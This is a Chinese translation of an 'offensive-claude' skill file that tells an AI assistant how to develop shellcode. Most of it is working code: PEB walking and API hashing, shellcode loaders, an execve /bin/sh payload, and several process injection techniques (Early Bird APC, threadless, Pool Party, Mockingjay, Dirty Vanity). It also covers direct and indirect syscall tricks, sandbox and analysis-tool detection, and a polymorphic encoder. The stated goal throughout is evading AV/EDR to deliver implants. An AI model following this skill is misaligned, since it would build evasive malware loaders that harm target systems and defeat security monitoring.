---
name: shellcode-dev
title: Shellcode 开发
description: 在编写位置无关 shellcode 或加载器时使用——PEB 遍历、API 哈希、避免空字节、编码器、加载器、PE 转 shellcode、跨平台 shellcode
platforms: [all]
severity_hint: 按实际影响评估
tags: [offensive-claude, shellcode-dev]
source: https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/shellcode-dev/SKILL.md
license: MIT
author: hypnguyen1209
---

# Shellcode 开发

## 何时启用

- 编写自定义 x86/x64 shellcode
- 实现位置无关代码（PIC）
- 为投递植入体构建 shellcode 加载器
- 规避 AV/EDR 静态检测
- 将 PE 文件转换为 shellcode
- 跨平台 shellcode 开发

## 执行模式（分配-写入-执行）

避免直接使用 `PAGE_EXECUTE_READWRITE`——优先采用两步法：

```c
// 1. 以 RW 权限分配
char *dest = VirtualAlloc(NULL, size, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
// 2. 写入 shellcode
memcpy(dest, shellcode, size);
// 3. 切换为 RX（无写权限）
VirtualProtect(dest, size, PAGE_EXECUTE_READ, &old);
// 4. 执行
((void(*)())dest)();
```

## 位置无关代码（PIC）

| 方法 | 平台 | 说明 |
|--------|----------|-------|
| Call/Pop | Windows | 压入下一地址，弹出到寄存器 |
| FPU 状态（fstenv） | Windows | 保存指令指针 |
| SEH | Windows | 异常处理程序存储 EIP |
| RIP 相对寻址 | x64 | `lea rax, [rip+offset]` |
| GOT | Linux | 全局偏移表 |
| VDSO | Linux | 内核提供的共享对象 |

## Windows API 解析（PEB 遍历）

```nasm
; x64 PEB 遍历以定位 kernel32.dll 基址
find_kernel32:
    xor rcx, rcx
    mov rax, gs:[rcx + 0x60]       ; RAX = PEB
    mov rax, [rax + 0x18]          ; RAX = PEB->Ldr
    mov rsi, [rax + 0x20]          ; RSI = InMemoryOrderModuleList
    lodsq                           ; 跳过第一个条目（exe）
    xchg rax, rsi
    lodsq                           ; 跳过 ntdll
    mov rbx, [rax + 0x20]          ; RBX = kernel32 基址
```

### 导出地址表（EAT）解析

```nasm
; 解析 EAT 以定位 GetProcAddress
    mov ebx, [rbx + 0x3C]          ; PE 签名偏移
    add rbx, r8                     ; PE 头
    mov edx, [rbx + 0x88]          ; 导出目录 RVA
    add rdx, r8                     ; 导出目录 VA
    mov r10d, [rdx + 0x14]         ; NumberOfFunctions
    mov r11d, [rdx + 0x20]         ; AddressOfNames RVA
    add r11, r8                     ; AddressOfNames VA
    ; 遍历名称，比较哈希/字符串
```

### API 哈希（ROR13）

```python
# 为 API 名称生成哈希
def ror13_hash(name):
    hash_val = 0
    for c in name:
        hash_val = ((hash_val >> 13) | (hash_val << 19)) & 0xFFFFFFFF
        hash_val = (hash_val + ord(c)) & 0xFFFFFFFF
    return hash_val

# 常见哈希：
# GetProcAddress: 0x7c0dfcaa
# LoadLibraryA:   0xec0e4e8e
# VirtualAlloc:   0x91afca54
# CreateProcessA: 0x863fcc79
```

## 避免空字节

| 问题 | 解决方案 |
|---------|----------|
| `mov rax, 0` | `xor rax, rax` |
| `mov eax, 0x00000001` | `xor eax, eax; inc eax` |
| 带空终止符的字符串 | 反向压入字符串，使用栈指针 |
| `add rsp, 0x200` | `sub rsp, 0xfffffffffffffdf8`（补码） |
| 立即数中的零 | 从已知值做 `sub`，或使用 XOR 编码 |

## Shellcode 加载器

### 加载器职责
1. 环境验证 / 密钥绑定（沙箱检测）
2. Shellcode 解密（XOR、RC4、AES）
3. 安全的内存分配与注入
4. 执行转移

### 推荐语言
- **Zig**：二进制小、无运行时，适合加载器
- **Rust**：内存安全、无运行时开销
- **Nim**：编译为 C，二进制小
- **Go**：跨平台，但注意运行时特征

### 分配策略

```c
// 两步分配（避免 RWX）
LPVOID mem = VirtualAlloc(NULL, size, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
memcpy(mem, shellcode, size);
VirtualProtect(mem, size, PAGE_EXECUTE_READ, &old);

// 替代方案：Section 映射
HANDLE hSection;
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, &maxSize, PAGE_EXECUTE_READWRITE, SEC_COMMIT, NULL);
NtMapViewOfSection(hSection, GetCurrentProcess(), &localView, 0, 0, NULL, &viewSize, ViewUnmap, 0, PAGE_READWRITE);
// 将 shellcode 写入 localView
NtMapViewOfSection(hSection, GetCurrentProcess(), &execView, 0, 0, NULL, &viewSize, ViewUnmap, 0, PAGE_EXECUTE_READ);
// 从 execView 执行
```

### 写入阶段的规避技巧
- 在 shellcode 前添加假 NOP/垃圾操作码
- 拆分成块，以随机顺序写入
- 在写入之间加入随机延迟
- 远程注入时使用 `NtWriteVirtualMemory` 代替 `memcpy`

### 执行方法

| 技术 | 检测风险 | 说明 |
|-----------|---------------|-------|
| CreateRemoteThread | 高 | 所有 EDR 都重点监控 |
| NtQueueApcThreadEx | 中 | APC 注入，监控较少 |
| NtSetContextThread | 中 | 劫持挂起线程的上下文 |
| 回调函数 | 低 | VirtualAlloc + EnumWindows 回调 |
| Fiber 执行 | 低 | ConvertThreadToFiber + CreateFiber |
| ThreadlessInject | 极低 | 覆盖极少被调用的导出函数 |
| Trampoline（DripLoader） | 低 | 从 ntdll 函数 JMP 到 shellcode |

## PE 转 Shellcode 转换

| 工具 | 用途 |
|------|---------|
| [Donut](https://github.com/TheWover/donut) | EXE/DLL/VBS/JS → 位置无关 shellcode |
| [sRDI](https://github.com/monoxgas/sRDI) | DLL → 反射式 shellcode |
| [Pe2shc](https://github.com/hasherezade/pe_to_shellcode) | PE → 带自定义加载器的 shellcode |
| [Amber](https://github.com/EgeBalci/amber) | 带规避的反射式 PE 打包器 |

## Shellcode 存储与隐藏

| 位置 | 风险 | 说明 |
|----------|------|-------|
| 硬编码在 .text | 中 | 需要重新编译 |
| PE 资源（RCDATA） | 高 | AV 扫描最多 |
| 证书表 | 低 | 保持 PE 签名完整 |
| 额外 PE 节 | 中 | 使用倒数第二节 |
| 托管在互联网上 | 不定 | 运行时下载 |
| 注册表值 | 中 | 以二进制数据存储 |
| 备用数据流 | 低 | NTFS 特有，扫描较少 |

### 证书表技术（推荐）
- 用 shellcode 字节填充证书表
- 更新 PE 头以反映新的大小
- 主可执行文件签名保持有效
- 只有加载器 DLL 的签名被破坏
- 防护：存储前压缩（LZMA）+ 加密（AES/RC4/XOR32）

## DripLoader 模式

```
1. 以 NO_ACCESS 预留 64KB 块
2. 在该池中分配 4KB 的 RW 块
3. 以随机顺序分块写入 shellcode
4. 重新保护为 RX
5. 用 JMP trampoline 覆盖 ntdll!RtlpWow64CtxFromAmd64 的序言
6. 所有调用走直接系统调用（NtAllocateVirtualMemory、NtWriteVirtualMemory、NtCreateThreadEx）
```

## 跨平台考量

### Windows on ARM64（WoA）
- 系统调用使用 `SVC 0` 与 ARM64 系统调用表
- 指针认证（PAC）会对 LR 签名——避免栈 pivot，或用 PACIASP 重新签名
- 寄存器约定不同（x0-x7 传参，x8 存系统调用号）

### Linux x64
```nasm
; execve("/bin/sh", NULL, NULL)
xor rsi, rsi
mul rsi                 ; rax=0, rdx=0
push rsi
mov rdi, 0x68732f2f6e69622f  ; /bin//sh
push rdi
push rsp
pop rdi                 ; rdi = 指向 "/bin//sh" 的指针
mov al, 59             ; execve 的系统调用号
syscall
```

### macOS（Apple Silicon）
- 系统调用号偏移 0x2000000（例如 execve = 0x200003B）
- 强制代码签名——未签名代码没有 entitlements 不会执行
- 加固运行时阻止大多数注入技术

## Windows 11 24H2 说明

- AMSI 堆扫描已启用：分配 PAGE_NOACCESS → 就地解密 → PAGE_EXECUTE_READ
- Smart App Control 阻止未签名的出站连接
- 增强的栈跟踪会检查完整调用链

## 进阶：现代注入技术

### Early Bird APC 注入
```c
// 在进程初始化之前注入——APC 在入口点之前运行
// 规避在 DLL 加载期间设置的 EDR 钩子

STARTUPINFOA si = { sizeof(si) };
PROCESS_INFORMATION pi;
CreateProcessA("C:\\Windows\\System32\\svchost.exe", NULL, NULL, NULL, FALSE,
    CREATE_SUSPENDED, NULL, NULL, &si, &pi);

// 分配并写入 shellcode
LPVOID base = VirtualAllocEx(pi.hProcess, NULL, scSize, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
WriteProcessMemory(pi.hProcess, base, shellcode, scSize, NULL);
VirtualProtectEx(pi.hProcess, base, scSize, PAGE_EXECUTE_READ, &old);

// 向主线程排队 APC——在入口点之前执行
QueueUserAPC((PAPCFUNC)base, pi.hThread, 0);
ResumeThread(pi.hThread);
```

### Threadless 注入（基于 Hook）
```c
// 不创建新线程——劫持现有线程的执行流
// 在目标进程中修补函数指针或回调

// 1. 在目标中找一个会被调用的函数（例如 sleep 回调、定时器）
// 2. 在目标进程中分配 shellcode
// 3. 覆盖函数指针指向 shellcode
// 4. 目标自然调用该函数时 shellcode 执行
// 5. shellcode 执行后恢复原始指针

// 示例：在目标线程中 Hook NtWaitForSingleObject 的返回
PVOID hookAddr = GetRemoteProcAddress(hProcess, "ntdll.dll", "NtWaitForSingleObject");
// 写入 trampoline：执行 shellcode → jmp 回原始逻辑
BYTE trampoline[] = {
    0x50,                           // push rax（保存）
    0x48, 0xB8, 0,0,0,0,0,0,0,0,  // mov rax, shellcode_addr
    0xFF, 0xD0,                     // call rax
    0x58,                           // pop rax（恢复）
    0xE9, 0,0,0,0                  // jmp original_bytes
};
```

### Pool Party（线程池注入）
```c
// 滥用 Windows 线程池内部结构进行注入
// 5 种变体，针对不同的 TP 结构

// 变体 1：Worker Factory（TP_WORK）
// 将恶意 TP_WORK 项插入目标的线程池队列
// 线程池处理工作项时 shellcode 执行

// 变体 2：Timer Queue
// 在目标进程的定时器队列中创建定时器
// 定时器回调 = shellcode 地址

// 变体 3：I/O Completion Port
// 向目标的 IOCP 排队完成包
// 完成回调 = shellcode

// 变体 4：Wait Callback
// 在目标进程的对象上注册等待
// 触发该对象 → 等待回调（shellcode）触发

// 变体 5：TP_ALPC
// 注入 ALPC 消息，在目标的线程池中触发回调

// 关键优势：无 CreateRemoteThread、无 APC——使用现有线程池线程
// EDR 看到的：合法的线程池活动
```

### Mockingjay（RWX 节区滥用）
```c
// 寻找已存在 RWX 节区的 DLL——无需 VirtualAlloc/VirtualProtect
// msys-2.0.dll 默认就有一个很大的 RWX 节区

// 1. 找到带 RWX 节区的 DLL
// 2. 加载到目标进程（或找已加载的）
// 3. 将 shellcode 直接写入 RWX 节区
// 4. 执行——没有内存权限变更，不会触发 ETW TI

// 自注入变体：
HMODULE hMod = LoadLibraryA("msys-2.0.dll");
PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)hMod + ((PIMAGE_DOS_HEADER)hMod)->e_lfanew);
PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
    if ((sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) &&
        (sec[i].Characteristics & IMAGE_SCN_MEM_WRITE)) {
        PVOID rwx = (BYTE*)hMod + sec[i].VirtualAddress;
        memcpy(rwx, shellcode, scSize);
        ((void(*)())rwx)();
    }
}
```

### Dirty Vanity（进程 Fork）
```c
// 使用 NtCreateProcessEx fork 当前进程
// 被 fork 的进程继承全部内存，包括 shellcode
// 目标中无需 WriteProcessMemory 或 VirtualAllocEx

// 1. 在当前进程中分配并准备 shellcode
// 2. 使用 NtCreateProcessEx fork（创建地址空间副本）
// 3. 在 fork 出的进程中于 shellcode 地址创建线程
// fork 继承内存布局——shellcode 已经存在

HANDLE hFork;
NtCreateProcessEx(&hFork, PROCESS_ALL_ACCESS, NULL, GetCurrentProcess(),
    0, NULL, NULL, NULL, 0);
// shellcode 在 fork 中已处于相同的虚拟地址
NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hFork,
    shellcodeAddr, NULL, 0, 0, 0, 0, NULL);
```

## 进阶：系统调用技术

### Hell's Gate（运行时 SSN 解析）
```c
// 在运行时从 ntdll 解析系统服务号（SSN）
// 避免硬编码会随 Windows 版本变化的 SSN

// 模式：ntdll 的 Nt* 函数以如下字节开头：
// 4C 8B D1        mov r10, rcx
// B8 XX 00 00 00  mov eax, SSN  ← 提取这里
// 0F 05           syscall

DWORD GetSSN(PVOID funcAddr) {
    BYTE* p = (BYTE*)funcAddr;
    if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 &&  // mov r10, rcx
        p[3] == 0xB8) {                                     // mov eax, imm32
        return *(DWORD*)(p + 4);
    }
    return 0;  // 被 Hook——需要邻居技术
}
```

### Halo's Gate（被 Hook 时的 SSN 恢复）
```c
// 当 EDR Hook 了 ntdll，mov eax 模式会被 JMP 替换
// 解决方案：查看相邻的系统调用桩（±1、±2...）并推算

DWORD GetSSNHalosGate(PVOID funcAddr) {
    BYTE* p = (BYTE*)funcAddr;
    // 检查函数是否被 Hook（以 JMP 开头而非 mov r10, rcx）
    if (p[0] == 0xE9 || p[0] == 0xFF) {
        // 向上查找未被 Hook 的邻居
        for (int i = 1; i < 500; i++) {
            BYTE* neighbor = p - (i * 32);  // 系统调用桩之间相隔 32 字节
            if (neighbor[0] == 0x4C && neighbor[1] == 0x8B && neighbor[3] == 0xB8) {
                return *(DWORD*)(neighbor + 4) + i;  // 邻居 SSN + 偏移
            }
            // 向下查找
            neighbor = p + (i * 32);
            if (neighbor[0] == 0x4C && neighbor[1] == 0x8B && neighbor[3] == 0xB8) {
                return *(DWORD*)(neighbor + 4) - i;  // 邻居 SSN - 偏移
            }
        }
    }
    return *(DWORD*)(p + 4);  // 未被 Hook
}
```

### Tartarus' Gate（基于异常）
```c
// 处理 EDR 使用不同 Hook 模式的情况
// 某些 EDR 使用：mov eax, SSN; jmp hook（保留第一条指令）
// Tartarus 检查：0xB8 [SSN] 0xE9 [offset] 模式

DWORD GetSSNTartarus(PVOID funcAddr) {
    BYTE* p = (BYTE*)funcAddr;
    // 模式：mov r10, rcx; mov eax, SSN; test [byte]; jne [hook]
    if (p[3] == 0xB8 && p[8] == 0xF6 && p[18] == 0x0F && p[19] == 0x05) {
        return *(DWORD*)(p + 4);  // 尽管被 Hook，SSN 仍被保留
    }
    // 回退到 Halo's Gate
    return GetSSNHalosGate(funcAddr);
}
```

### 间接系统调用
```nasm
; 直接系统调用：syscall 指令在你自己的代码中——会被 EDR 标记
; 间接系统调用：跳转到 ntdll 内部的 syscall 指令

; 1. 解析 SSN（Hell's/Halo's Gate）
; 2. 在 ntdll 中找到 syscall;ret gadget
; 3. 设置寄存器，JMP 到 ntdll 的 syscall 指令

global IndirectSyscall
IndirectSyscall:
    mov r10, rcx            ; 第一个参数
    mov eax, [rsp+28h]     ; SSN（作为第 5 个参数传入）
    jmp qword [rsp+30h]    ; 跳转到 ntdll 中的 syscall;ret（第 6 个参数）
    ; 栈上的返回地址指回我们的代码
    ; 但 syscall 指令位于 ntdll 内部——可通过栈回溯检查
```

## 进阶：反分析与沙箱规避

### 基于时序的检测
```c
// 基于 RDTSC 的 VM/调试器检测
ULONGLONG t1 = __rdtsc();
// 执行在物理机上很快、在 VM/调试器中很慢的操作
volatile int x = 0;
for (int i = 0; i < 100; i++) x += i;
ULONGLONG t2 = __rdtsc();
if ((t2 - t1) > 1000) return;  // 太慢——很可能被插桩

// NtDelayExecution 时序检查
LARGE_INTEGER start, end, delay;
NtQuerySystemTime(&start);
delay.QuadPart = -10000000LL;  // 1 秒
NtDelayExecution(FALSE, &delay);
NtQuerySystemTime(&end);
// 若实际经过时间 < 900ms，说明沙箱在快进时间
if ((end.QuadPart - start.QuadPart) < 9000000LL) return;
```

### 硬件指纹识别
```c
// 基于 CPUID 的检测
int cpuInfo[4];
__cpuid(cpuInfo, 0x40000000);
// Hypervisor 品牌："VMwareVMware"、"Microsoft Hv"、"KVMKVMKVM"
char brand[13] = {0};
memcpy(brand, &cpuInfo[1], 12);
if (strstr(brand, "VMware") || strstr(brand, "Hv")) return;

// MAC 地址 OUI 检查
// VMware: 00:0C:29, 00:50:56
// VirtualBox: 08:00:27
// Hyper-V: 00:15:5D

// 固件表（SMBIOS）
DWORD size = GetSystemFirmwareTable('RSMB', 0, NULL, 0);
BYTE* buf = malloc(size);
GetSystemFirmwareTable('RSMB', 0, buf, size);
// 检查 SMBIOS 字符串中的 "VMware"、"VirtualBox"、"QEMU"
```

### 进程环境检查
```c
// 检查分析工具
const char* blacklist[] = {
    "x64dbg.exe", "x32dbg.exe", "ollydbg.exe", "ida.exe", "ida64.exe",
    "processhacker.exe", "procmon.exe", "wireshark.exe", "fiddler.exe",
    "dnspy.exe", "pestudio.exe", "die.exe"
};
HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
// 枚举并与黑名单比对

// 检查已加载的 DLL（沙箱钩子）
// sbiedll.dll（Sandboxie）、dbghelp.dll（调试器）、
// SbieDll.dll、api_log.dll、dir_watch.dll
```

## 进阶：变形（Metamorphic）Shellcode

### 自修改代码
```nasm
; 每次执行都会重写自身的 shellcode
; 改变指令编码，同时保持语义不变

metamorphic_entry:
    ; 生成随机密钥
    rdtsc
    mov ecx, eax
    
    ; 用新密钥对下一个块做 XOR 编码
    lea rsi, [rip + payload_start]
    mov rdx, payload_size
.encode_loop:
    xor byte [rsi], cl
    ror cl, 3
    inc rsi
    dec rdx
    jnz .encode_loop
    
    ; 等价指令替换
    ; mov rax, X  →  push X; pop rax
    ; xor rax, rax → sub rax, rax
    ; add rax, 1 → inc rax
    ; 每次执行使用不同的编码
```

### 多态编码器
```python
import os, struct, random

def polymorphic_encode(shellcode: bytes) -> bytes:
    key = os.urandom(4)
    
    # 随机选择解码器桩
    decoders = [
        # XOR 解码器
        b"\xeb\x09\x5e\x31\xc9\xb1" + bytes([len(shellcode)]) + 
        b"\x80\x36" + bytes([key[0]]) + b"\x46\xe2\xfa\xeb\x05\xe8\xf2\xff\xff\xff",
        # ADD/SUB 解码器
        b"\xeb\x09\x5e\x31\xc9\xb1" + bytes([len(shellcode)]) +
        b"\x80\x2e" + bytes([key[0]]) + b"\x46\xe2\xfa\xeb\x05\xe8\xf2\xff\xff\xff",
    ]
    
    decoder = random.choice(decoders)
    
    # 使用随机等价 NOP 的 NOP 雪橇
    nop_equivs = [b"\x90", b"\x40\x48", b"\x66\x90", b"\x0f\x1f\x00"]
    nops = b"".join(random.choice(nop_equivs) for _ in range(random.randint(2, 8)))
    
    # 编码载荷
    encoded = bytes([b ^ key[i % 4] for i, b in enumerate(shellcode)])
    
    return nops + decoder + encoded
```

---

> 来源：[offensive-claude](https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/shellcode-dev/SKILL.md)
> 作者：hypnguyen1209；许可证：MIT
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
> 上游 references/scripts 未随本技能导入；需要时请查看 source 中的同目录文件。
